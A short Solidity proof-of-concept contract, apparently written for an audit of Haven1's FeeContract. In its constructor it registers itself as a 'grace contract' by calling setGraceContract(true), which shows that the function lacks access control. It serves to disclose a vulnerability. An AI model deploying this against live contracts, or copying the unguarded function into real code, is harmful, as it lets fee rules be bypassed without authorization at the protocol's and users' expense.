// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IFeeContractGrace {
    function setGraceContract(bool status_) external;
}

/**
 * @title PoCSelfishContract
 * @notice Demonstrates that ANY contract — including one whose constructor
 *         is executed by an unauthorized address — can self-register as a
 *         grace contract on Haven1's FeeContract by simply calling
 *         setGraceContract(true) from its own context. The lack of access
 *         control on FeeContract.setGraceContract permits this without any
 *         prior admin action or registration.
 *
 *         For the Haven1 audit (FeeContract.setGraceContract permissionless).
 */
contract PoCSelfishContract {
    constructor(address fee_) {
        IFeeContractGrace(fee_).setGraceContract(true);
    }
}
